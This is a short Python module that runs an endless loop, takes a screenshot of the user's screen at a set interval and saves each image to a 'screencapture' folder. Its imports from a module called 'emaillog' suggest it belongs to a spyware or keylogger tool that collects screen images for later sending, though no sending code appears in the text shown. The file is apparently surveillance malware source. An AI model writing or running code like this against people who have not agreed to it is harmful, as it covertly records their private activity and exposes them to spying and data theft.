import time, os, emaillog
from helpers import get_time

from PIL import ImageGrab

# Parameters
from param import SCREEN_CAPTURE_LOOP_TIME

# Takes a screenshot of the user's current computer screen every SCREEN_CAPTURE_LOOP_TIME
# Stores screenshot in screencapture folder
def take_screencapture_loop():
    while True:
        time.sleep(SCREEN_CAPTURE_LOOP_TIME)

        screenshot = ImageGrab.grab()
        curr_time = get_time()

        try:
            screenshot.save(os.path.join(f'{emaillog.working_folder}/screencapture', f'screenshot_{curr_time}.png'))
        except FileNotFoundError:
            try:
                os.mkdir(f'{emaillog.working_folder}/screencapture')
            except FileExistsError:
                pass

            screenshot.save(os.path.join(f'{emaillog.working_folder}/screencapture', f'screenshot_{curr_time}.png'))
            